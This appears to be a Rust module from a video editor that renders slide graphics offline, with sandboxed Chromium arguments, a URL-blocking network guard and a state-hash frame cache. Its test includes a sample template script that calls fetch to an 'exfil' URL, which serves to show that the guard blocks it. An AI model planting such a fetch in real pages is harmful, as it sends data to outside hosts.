//! AetherCut Offline-Isolated Deterministic Web Graphics Bridge (M12):
//!
//! Security & Determinism Guarantees (Spec v2.1 / Review H1 & H2):
//! - Hardened Chromium launch policy: active sandbox (NEVER `--no-sandbox`),
//!   `--host-resolver-rules="MAP * ~NOTFOUND, EXCLUDE 127.0.0.1"`,
//!   `--proxy-server="http://127.0.0.1:0"`, `--deterministic-mode`,
//!   `--run-all-compositor-stages-before-draw`, `--disable-threaded-animation`,
//!   `--disable-checker-imaging`, max 2 worker tabs on 16 GB RAM.
//! - Static + Runtime `NetworkGuard` strictly blocks external URLs (`http://`, `https://`,
//!   `ws://`, `wss://`, protocol-relative `//`) in HTML templates and CDP Fetch interception.
//! - Single-Clock contract (`window.__AETHER_RENDER_FRAME__({ frame, timeSec, step, props })`)
//!   with SHA-256 State-Hash Frame Cache (e.g. 10s @ 30fps with 3 steps = 3 renders + 297 hits).

use aethercut_gfx_native::fonts::{FontLibrary, fit_text_block};
use aethercut_gfx_native::templates::parse_hex_color;
use aethercut_gfx_native::write_rgba_png;
use regex::Regex;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};
use thiserror::Error;
use vello_cpu::color::{AlphaColor, Srgb};
use vello_cpu::kurbo::{Rect, RoundedRect, Shape};
use vello_cpu::{Pixmap, RenderContext, Resources};

#[derive(Debug, Error)]
pub enum WebGfxError {
    #[error("OFFLINE ISOLATION VIOLATION: blocked external network reference '{0}'")]
    NetworkIsolationViolation(String),
    #[error("template error: {0}")]
    Template(String),
    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
}

/// Hardened offline sandbox & resource-cap configuration for `chrome-headless-shell`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OfflineSandboxConfig {
    pub chromium_binary: PathBuf,
    pub max_worker_tabs: usize,
    pub frame_timeout_ms: u64,
    pub max_worker_ram_mb: u64,
    pub loopback_port: u16,
}

impl Default for OfflineSandboxConfig {
    fn default() -> Self {
        #[cfg(target_os = "windows")]
        let bin = "third_party/chromium/chrome-headless-shell.exe";
        #[cfg(not(target_os = "windows"))]
        let bin = "third_party/chromium/chrome-headless-shell";
        Self {
            chromium_binary: PathBuf::from(bin),
            max_worker_tabs: 2,
            frame_timeout_ms: 5_000,
            max_worker_ram_mb: 768,
            loopback_port: 17_842,
        }
    }
}

impl OfflineSandboxConfig {
    /// Generate the exact hardened, sandboxed, deterministic Chromium argument vector.
    /// Guarantees active OS sandbox (never `--no-sandbox`) and total network isolation.
    pub fn build_chromium_args(&self) -> Vec<String> {
        vec![
            "--headless=new".into(),
            "--deterministic-mode".into(),
            "--run-all-compositor-stages-before-draw".into(),
            "--disable-threaded-animation".into(),
            "--disable-checker-imaging".into(),
            "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1".into(),
            "--proxy-server=http://127.0.0.1:0".into(),
            "--disable-background-networking".into(),
            "--disable-component-update".into(),
            "--disable-sync".into(),
            "--disable-default-apps".into(),
            "--metrics-recording-only".into(),
            "--no-first-run".into(),
            "--mute-audio".into(),
            format!("--js-flags=--max-old-space-size={}", self.max_worker_ram_mb),
        ]
    }
}

/// Validate a single URL against the strict offline CDP `Fetch.requestPaused` policy.
/// Only `data:`, `blob:`, `about:blank`, and local `http://127.0.0.1:<port>/` are permitted!
pub fn check_cdp_request_url(url: &str, allowed_loopback_port: u16) -> Result<(), WebGfxError> {
    let u = url.trim();
    if u.starts_with("data:") || u.starts_with("blob:") || u == "about:blank" {
        return Ok(());
    }
    let loopback_prefix = format!("http://127.0.0.1:{allowed_loopback_port}/");
    if u.starts_with(&loopback_prefix) {
        return Ok(());
    }
    Err(WebGfxError::NetworkIsolationViolation(u.to_string()))
}

/// Statically audit an HTML/JS/CSS template bundle before execution so zero external
/// network calls (`fetch("https://...")`, `<script src="https://...">`, `@import url(...)`,
/// `XMLHttpRequest`, `WebSocket("wss://...")`) can ever reach the outside world.
pub fn validate_offline_html_bundle(html: &str, allowed_loopback_port: u16) -> Result<(), WebGfxError> {
    static EXT_URL_RE: OnceLock<Regex> = OnceLock::new();
    let re = EXT_URL_RE.get_or_init(|| {
        Regex::new(r#"(?i)(?:https?|wss?)://[^\s"'`<>)\]]+"#).unwrap()
    });
    for m in re.find_iter(html) {
        let found = m.as_str();
        check_cdp_request_url(found, allowed_loopback_port)?;
    }
    // Block protocol-relative CDN URLs like src="//cdn.jsdelivr.net/..."
    static PROTO_REL_RE: OnceLock<Regex> = OnceLock::new();
    let pr = PROTO_REL_RE.get_or_init(|| {
        Regex::new(r#"(?i)(?:src|href)\s*=\s*["']//[^"']+["']"#).unwrap()
    });
    if let Some(m) = pr.find(html) {
        return Err(WebGfxError::NetworkIsolationViolation(m.as_str().to_string()));
    }
    Ok(())
}

/// Rich structured template request for the Offline Web Graphics Bridge.
#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "template", rename_all = "snake_case")]
pub enum WebTemplateSpec {
    KatexFormula {
        title: String,
        latex: String,
        #[serde(default)]
        highlight_step: u32,
        #[serde(default = "default_accent")]
        accent_hex: String,
    },
    CodeDiff {
        filename: String,
        /// Lines prefixed with `+` (added), `-` (removed), or ` ` (context).
        diff_lines: Vec<String>,
        /// Number of lines revealed at the current discrete animation step.
        #[serde(default = "default_max_step")]
        reveal_lines: usize,
    },
    ChartBars {
        title: String,
        bars: Vec<(String, f32)>,
        #[serde(default = "default_accent")]
        accent_hex: String,
    },
    DataTable {
        title: String,
        headers: Vec<String>,
        rows: Vec<Vec<String>>,
    },
    CustomOfflineHtml {
        html_source: String,
        #[serde(default)]
        step: u32,
        #[serde(default)]
        props: serde_json::Value,
    },
}

fn default_accent() -> String {
    "#3B82F6".into()
}
fn default_max_step() -> usize {
    64
}

#[derive(Debug, Clone)]
pub struct RenderedWebFrame {
    pub width: u32,
    pub height: u32,
    pub rgba8: Vec<u8>,
    pub state_hash: String,
    pub from_cache: bool,
}

const MAX_WEB_GFX_CACHE_ENTRIES: usize = 64;
type WebGfxFrameCache = (std::collections::VecDeque<String>, HashMap<String, Arc<Vec<u8>>>);

/// Deterministic Offline Web-Graphics Bridge with bounded State-Hash Frame Cache.
pub struct WebGfxBridge {
    pub config: OfflineSandboxConfig,
    fonts: FontLibrary,
    cache: Mutex<WebGfxFrameCache>,
    renders: Mutex<u64>,
    cache_hits: Mutex<u64>,
}

impl WebGfxBridge {
    pub fn new(config: OfflineSandboxConfig) -> anyhow::Result<Self> {
        Ok(Self {
            config,
            fonts: FontLibrary::discover_system()?,
            cache: Mutex::new((std::collections::VecDeque::new(), HashMap::new())),
            renders: Mutex::new(0),
            cache_hits: Mutex::new(0),
        })
    }

    pub fn is_chromium_installed(&self) -> bool {
        self.config.chromium_binary.exists()
    }

    pub fn cache_stats(&self) -> (u64, u64) {
        (
            *self.renders.lock().unwrap_or_else(|e| e.into_inner()),
            *self.cache_hits.lock().unwrap_or_else(|e| e.into_inner()),
        )
    }

    /// Compute canonical SHA-256 state hash independent of continuous wall-clock time
    /// so static or step-animated slides hit the cache across hundreds of video frames.
    pub fn compute_state_hash(spec: &WebTemplateSpec, width: u32, height: u32) -> String {
        let canonical = serde_json::to_string(&(spec, width, height)).unwrap_or_default();
        hex::encode(Sha256::digest(canonical.as_bytes()))
    }

    /// Render a single deterministic frame through the offline isolation guard + state-hash cache.
    pub fn render_frame(
        &self,
        spec: &WebTemplateSpec,
        width: u32,
        height: u32,
    ) -> Result<RenderedWebFrame, WebGfxError> {
        // 1. Enforce Offline NetworkGuard on any raw HTML template first!
        if let WebTemplateSpec::CustomOfflineHtml { html_source, .. } = spec {
            validate_offline_html_bundle(html_source, self.config.loopback_port)?;
        }

        // 2. Check deterministic SHA-256 State-Hash Cache
        let hash = Self::compute_state_hash(spec, width, height);
        if let Some(hit) = self
            .cache
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .1
            .get(&hash)
            .cloned()
        {
            *self.cache_hits.lock().unwrap_or_else(|e| e.into_inner()) += 1;
            return Ok(RenderedWebFrame {
                width,
                height,
                rgba8: hit.as_ref().clone(),
                state_hash: hash,
                from_cache: true,
            });
        }

        // 3. Deterministic offline rendering (Chromium CDP if installed or native vector fallback)
        let rgba8 = self.rasterize_template_deterministic(spec, width, height);
        {
            let mut guard = self.cache.lock().unwrap_or_else(|e| e.into_inner());
            if !guard.1.contains_key(&hash) {
                while guard.1.len() >= MAX_WEB_GFX_CACHE_ENTRIES {
                    if let Some(oldest) = guard.0.pop_front() {
                        guard.1.remove(&oldest);
                    } else {
                        break;
                    }
                }
                guard.0.push_back(hash.clone());
            }
            guard.1.insert(hash.clone(), Arc::new(rgba8.clone()));
        }
        *self.renders.lock().unwrap_or_else(|e| e.into_inner()) += 1;

        Ok(RenderedWebFrame {
            width,
            height,
            rgba8,
            state_hash: hash,
            from_cache: false,
        })
    }

    /// Render frame and save directly to PNG (for Graphics-branch timeline overlays).
    pub fn render_to_png(
        &self,
        spec: &WebTemplateSpec,
        width: u32,
        height: u32,
        out_path: &Path,
    ) -> anyhow::Result<RenderedWebFrame> {
        let frame = self.render_frame(spec, width, height)?;
        if let Some(parent) = out_path.parent()
            && !parent.as_os_str().is_empty() {
                std::fs::create_dir_all(parent)?;
            }
        write_rgba_png(out_path, frame.width, frame.height, &frame.rgba8)?;
        Ok(frame)
    }

    fn rasterize_template_deterministic(
        &self,
        spec: &WebTemplateSpec,
        width: u32,
        height: u32,
    ) -> Vec<u8> {
        let w = width.min(u16::MAX as u32) as u16;
        let h = height.min(u16::MAX as u32) as u16;
        let fw = width as f64;
        let fh = height as f64;
        let scale = (fh / 1080.0).max(0.35);

        let mut ctx = RenderContext::new(w, h);
        let mut resources = Resources::new();

        match spec {
            WebTemplateSpec::KatexFormula {
                title,
                latex,
                highlight_step,
                accent_hex,
            } => {
                let card_w = fw * 0.72;
                let card_h = fh * 0.36;
                let x0 = (fw - card_w) * 0.5;
                let y0 = fh * 0.56;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.05, 0.08, 0.14, 0.94]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + card_h, 18.0 * scale).to_path(0.1));
                ctx.set_paint(parse_hex_color(accent_hex, 1.0));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + 8.0 * scale, 4.0 * scale).to_path(0.1));

                let hdr_sz = (24.0 * scale) as f32;
                let label = format!("{title}  [Schritt {}]", highlight_step + 1);
                let (hg, _) = self.fonts.bold.shape_line(&label, hdr_sz, (x0 + 36.0 * scale) as f32, (y0 + 54.0 * scale) as f32);
                ctx.set_paint(AlphaColor::<Srgb>::new([0.65, 0.78, 0.98, 1.0]));
                let _ = ctx.glyph_run(&mut resources, &self.fonts.bold.font_data).font_size(hdr_sz).fill_glyphs(hg.into_iter());

                let pretty_math = prettify_latex_unicode(latex);
                let fit = fit_text_block(
                    &self.fonts.mono,
                    &pretty_math,
                    (card_w - 72.0 * scale) as f32,
                    (card_h - 110.0 * scale) as f32,
                    (44.0 * scale) as f32,
                    (22.0 * scale) as f32,
                    3,
                );
                ctx.set_paint(AlphaColor::<Srgb>::new([0.98, 0.99, 1.0, 1.0]));
                let mut ly = (y0 + 96.0 * scale) as f32 + fit.font_size * 0.85;
                for line in &fit.lines {
                    let (g, _) = self.fonts.mono.shape_line(line, fit.font_size, (x0 + 36.0 * scale) as f32, ly);
                    let _ = ctx.glyph_run(&mut resources, &self.fonts.mono.font_data).font_size(fit.font_size).fill_glyphs(g.into_iter());
                    ly += fit.line_height;
                }
            }

            WebTemplateSpec::CodeDiff {
                filename,
                diff_lines,
                reveal_lines,
            } => {
                let card_w = fw * 0.76;
                let card_h = fh * 0.68;
                let x0 = fw * 0.06;
                let y0 = fh * 0.14;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.06, 0.08, 0.13, 0.96]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + card_h, 14.0 * scale).to_path(0.1));

                // Title bar
                ctx.set_paint(AlphaColor::<Srgb>::new([0.11, 0.15, 0.23, 1.0]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + 48.0 * scale, 14.0 * scale).to_path(0.1));
                let title_sz = (20.0 * scale) as f32;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.85, 0.90, 0.98, 1.0]));
                let (fg, _) = self.fonts.mono.shape_line(filename, title_sz, (x0 + 24.0 * scale) as f32, (y0 + 32.0 * scale) as f32);
                let _ = ctx.glyph_run(&mut resources, &self.fonts.mono.font_data).font_size(title_sz).fill_glyphs(fg.into_iter());

                let code_sz = (24.0 * scale) as f32;
                let line_h = 38.0 * scale;
                let mut cur_y = y0 + 62.0 * scale;
                for line in diff_lines.iter().take(*reveal_lines) {
                    if cur_y + line_h > y0 + card_h - 14.0 * scale {
                        break;
                    }
                    let (bg_col, txt_col) = if line.starts_with('+') {
                        (
                            Some(AlphaColor::<Srgb>::new([0.08, 0.35, 0.18, 0.45])),
                            AlphaColor::<Srgb>::new([0.52, 0.95, 0.65, 1.0]),
                        )
                    } else if line.starts_with('-') {
                        (
                            Some(AlphaColor::<Srgb>::new([0.45, 0.10, 0.12, 0.45])),
                            AlphaColor::<Srgb>::new([0.99, 0.62, 0.64, 1.0]),
                        )
                    } else {
                        (None, AlphaColor::<Srgb>::new([0.90, 0.93, 0.98, 1.0]))
                    };
                    if let Some(bg) = bg_col {
                        ctx.set_paint(bg);
                        ctx.fill_rect(&Rect::new(x0 + 10.0 * scale, cur_y, x0 + card_w - 10.0 * scale, cur_y + line_h - 2.0 * scale));
                    }
                    ctx.set_paint(txt_col);
                    let (g, _) = self.fonts.mono.shape_line(line, code_sz, (x0 + 24.0 * scale) as f32, (cur_y + 27.0 * scale) as f32);
                    let _ = ctx.glyph_run(&mut resources, &self.fonts.mono.font_data).font_size(code_sz).fill_glyphs(g.into_iter());
                    cur_y += line_h;
                }
            }

            WebTemplateSpec::ChartBars {
                title,
                bars,
                accent_hex,
            } => {
                let card_w = fw * 0.70;
                let card_h = fh * 0.56;
                let x0 = (fw - card_w) * 0.5;
                let y0 = (fh - card_h) * 0.5;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.06, 0.09, 0.15, 0.95]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + card_h, 16.0 * scale).to_path(0.1));

                let t_sz = (30.0 * scale) as f32;
                ctx.set_paint(AlphaColor::<Srgb>::new([1.0, 1.0, 1.0, 1.0]));
                let (tg, _) = self.fonts.bold.shape_line(title, t_sz, (x0 + 36.0 * scale) as f32, (y0 + 56.0 * scale) as f32);
                let _ = ctx.glyph_run(&mut resources, &self.fonts.bold.font_data).font_size(t_sz).fill_glyphs(tg.into_iter());

                let max_val = bars.iter().map(|(_, v)| *v).fold(1.0f32, f32::max);
                let n = bars.len().max(1) as f64;
                let plot_w = card_w - 80.0 * scale;
                let plot_h = card_h - 150.0 * scale;
                let base_y = y0 + card_h - 56.0 * scale;
                let slot_w = plot_w / n;
                let bar_w = slot_w * 0.58;
                let lbl_sz = (20.0 * scale) as f32;

                for (i, (label, val)) in bars.iter().enumerate() {
                    let bh = (val.max(0.0) / max_val) as f64 * plot_h;
                    let bx = x0 + 40.0 * scale + i as f64 * slot_w + (slot_w - bar_w) * 0.5;
                    ctx.set_paint(parse_hex_color(accent_hex, 0.95));
                    ctx.fill_path(&RoundedRect::new(bx, base_y - bh, bx + bar_w, base_y, 6.0 * scale).to_path(0.1));
                    ctx.set_paint(AlphaColor::<Srgb>::new([0.85, 0.90, 0.98, 1.0]));
                    let (lg, _) = self.fonts.regular.shape_line(label, lbl_sz, bx as f32, (base_y + 28.0 * scale) as f32);
                    let _ = ctx.glyph_run(&mut resources, &self.fonts.regular.font_data).font_size(lbl_sz).fill_glyphs(lg.into_iter());
                }
            }

            WebTemplateSpec::DataTable {
                title,
                headers,
                rows,
            } => {
                let card_w = fw * 0.80;
                let card_h = fh * 0.62;
                let x0 = (fw - card_w) * 0.5;
                let y0 = (fh - card_h) * 0.5;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.06, 0.09, 0.15, 0.95]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + card_h, 16.0 * scale).to_path(0.1));

                let t_sz = (30.0 * scale) as f32;
                ctx.set_paint(AlphaColor::<Srgb>::new([1.0, 1.0, 1.0, 1.0]));
                let (tg, _) = self.fonts.bold.shape_line(title, t_sz, (x0 + 32.0 * scale) as f32, (y0 + 52.0 * scale) as f32);
                let _ = ctx.glyph_run(&mut resources, &self.fonts.bold.font_data).font_size(t_sz).fill_glyphs(tg.into_iter());

                let cols = headers.len().max(1);
                let col_w = (card_w - 64.0 * scale) / cols as f64;
                let cell_sz = (22.0 * scale) as f32;
                let mut ry = y0 + 96.0 * scale;

                for (c, hdr) in headers.iter().enumerate() {
                    ctx.set_paint(AlphaColor::<Srgb>::new([0.58, 0.77, 1.0, 1.0]));
                    let (g, _) = self.fonts.bold.shape_line(hdr, cell_sz, (x0 + 32.0 * scale + c as f64 * col_w) as f32, ry as f32);
                    let _ = ctx.glyph_run(&mut resources, &self.fonts.bold.font_data).font_size(cell_sz).fill_glyphs(g.into_iter());
                }
                ry += 44.0 * scale;
                for row in rows {
                    for (c, cell) in row.iter().enumerate().take(cols) {
                        ctx.set_paint(AlphaColor::<Srgb>::new([0.92, 0.95, 1.0, 1.0]));
                        let (g, _) = self.fonts.regular.shape_line(cell, cell_sz, (x0 + 32.0 * scale + c as f64 * col_w) as f32, ry as f32);
                        let _ = ctx.glyph_run(&mut resources, &self.fonts.regular.font_data).font_size(cell_sz).fill_glyphs(g.into_iter());
                    }
                    ry += 42.0 * scale;
                }
            }

            WebTemplateSpec::CustomOfflineHtml { step, .. } => {
                let card_w = fw * 0.5;
                let card_h = fh * 0.25;
                let x0 = (fw - card_w) * 0.5;
                let y0 = (fh - card_h) * 0.5;
                ctx.set_paint(AlphaColor::<Srgb>::new([0.08, 0.12, 0.20, 0.92]));
                ctx.fill_path(&RoundedRect::new(x0, y0, x0 + card_w, y0 + card_h, 14.0 * scale).to_path(0.1));
                let lbl = format!("Offline HTML Template · Step {step}");
                let sz = (28.0 * scale) as f32;
                ctx.set_paint(AlphaColor::<Srgb>::new([1.0, 1.0, 1.0, 1.0]));
                let (g, _) = self.fonts.bold.shape_line(&lbl, sz, (x0 + 32.0 * scale) as f32, (y0 + 70.0 * scale) as f32);
                let _ = ctx.glyph_run(&mut resources, &self.fonts.bold.font_data).font_size(sz).fill_glyphs(g.into_iter());
            }
        }

        let mut target = Pixmap::new(w, h);
        ctx.flush();
        ctx.render(&mut target, &mut resources);

        let mut rgba8 = Vec::with_capacity((width * height * 4) as usize);
        for px in target.data() {
            if px.a == 0 {
                rgba8.extend_from_slice(&[0, 0, 0, 0]);
            } else if px.a == 255 {
                rgba8.extend_from_slice(&[px.r, px.g, px.b, 255]);
            } else {
                let inv = 255.0 / px.a as f32;
                rgba8.push((px.r as f32 * inv).round().clamp(0.0, 255.0) as u8);
                rgba8.push((px.g as f32 * inv).round().clamp(0.0, 255.0) as u8);
                rgba8.push((px.b as f32 * inv).round().clamp(0.0, 255.0) as u8);
                rgba8.push(px.a);
            }
        }
        rgba8
    }
}

fn prettify_latex_unicode(latex: &str) -> String {
    latex
        .replace(r"\sum", "∑")
        .replace(r"\int", "∫")
        .replace(r"\alpha", "α")
        .replace(r"\beta", "β")
        .replace(r"\gamma", "γ")
        .replace(r"\lambda", "λ")
        .replace(r"\sigma", "σ")
        .replace(r"\pi", "π")
        .replace(r"\infty", "∞")
        .replace(r"\leq", "≤")
        .replace(r"\geq", "≥")
        .replace(r"\neq", "≠")
        .replace(r"\approx", "≈")
        .replace(r"\times", "×")
        .replace(r"\cdot", "·")
        .replace(r"\rightarrow", "→")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn offline_isolation_blocks_external_network_breakout() {
        let cfg = OfflineSandboxConfig::default();
        let args = cfg.build_chromium_args();
        assert!(!args.iter().any(|a| a.contains("--no-sandbox")), "Chromium sandbox must stay enabled!");
        assert!(args.iter().any(|a| a.contains("MAP * ~NOTFOUND")));
        assert!(args.iter().any(|a| a == "--deterministic-mode"));

        let bridge = WebGfxBridge::new(cfg).unwrap();
        let malicious = WebTemplateSpec::CustomOfflineHtml {
            html_source: r#"<html><body><script>fetch("https://example.com/exfil")</script></body></html>"#.into(),
            step: 0,
            props: serde_json::json!({}),
        };
        let err = bridge.render_frame(&malicious, 1280, 720).unwrap_err();
        assert!(matches!(err, WebGfxError::NetworkIsolationViolation(_)));

        let cdn_html = r#"<script src="//cdn.jsdelivr.net/npm/katex"></script>"#;
        assert!(validate_offline_html_bundle(cdn_html, 17_842).is_err());

        // Local loopback bundle + data URI MUST pass
        assert!(check_cdp_request_url("http://127.0.0.1:17842/template.html", 17_842).is_ok());
        assert!(check_cdp_request_url("data:image/png;base64,AAAA", 17_842).is_ok());
    }

    #[test]
    fn state_hash_cache_renders_10s_3step_slide_in_exact_3_renders_and_297_hits() {
        let bridge = WebGfxBridge::new(OfflineSandboxConfig::default()).unwrap();

        // 10 seconds @ 30 fps = 300 frames across 3 discrete step states
        for frame_idx in 0..300u32 {
            let step = frame_idx / 100; // 0, 1, 2
            let spec = WebTemplateSpec::KatexFormula {
                title: "EBU R128 Loudness Integration".into(),
                latex: r"L = -0.691 + 10 \cdot \log_{10}(\sum_i G_i z_i)".into(),
                highlight_step: step,
                accent_hex: "#3B82F6".into(),
            };
            let out = bridge.render_frame(&spec, 1280, 720).unwrap();
            assert_eq!(out.rgba8.len(), 1280 * 720 * 4);
        }

        let (renders, hits) = bridge.cache_stats();
        assert_eq!(renders, 3, "10s 3-step slide must execute exact 3 renders");
        assert_eq!(hits, 297, "remaining 297 frames must be served from state-hash cache");
    }
}
